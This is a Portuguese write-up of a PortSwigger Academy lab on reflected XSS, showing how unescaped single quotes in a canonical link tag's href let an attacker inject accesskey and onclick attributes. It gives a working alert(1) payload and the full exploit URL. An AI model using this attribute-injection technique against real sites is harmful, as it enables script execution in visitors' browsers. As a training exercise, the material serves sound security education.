# Lab 20 — Reflected XSS in canonical link tag

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-canonical-link-tag  
**Categoria:** XSS

## Objetivo
Injetar no atributo `href` de uma tag `<link rel="canonical">` e chamar `alert()` via tecla de acesso.

## Vulnerabilidade
O input do usuário (path da URL) é refletido dentro do atributo `href` de uma tag `<link>` canônica no `<head>` do HTML. Os colchetes angulares são escapados, mas aspas simples não, permitindo injetar novos atributos. Tags `<link>` no `<head>` não disparam eventos de mouse, mas suportam `accesskey` + `onclick`.

```html
<link rel="canonical" href="https://[LAB-ID].web-security-academy.net/[INPUT DO USUÁRIO]"/>
```

## Passos para resolver
1. Acesse o lab e observe a tag `<link rel="canonical">` no código-fonte
2. Adicione o payload diretamente ao path da URL (após o domínio)
3. Verifique que a tag resultante contém `accesskey` e `onclick`
4. Para disparar no Chrome (Windows/Linux): pressione `Alt+Shift+X`

## Payload
```
'accesskey='x'onclick='alert(1)
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/'accesskey='x'onclick='alert(1)
```

## Por que funciona
O HTML resultante fica:
```html
<link rel="canonical" href="https://[LAB-ID].web-security-academy.net/'accesskey='x'onclick='alert(1)'"/>
```

O navegador parseia os atributos separados por espaço/aspa — as aspas simples funcionam como delimitadores de atributos, criando efetivamente:
```html
<link rel="canonical" href="..." accesskey='x' onclick='alert(1)'/>
```
O atributo `accesskey='x'` define a tecla de acesso como `x`. No Chrome (Windows/Linux), `Alt+Shift+X` aciona o elemento, disparando `onclick=alert(1)`. Esta solução funciona apenas no Chrome.
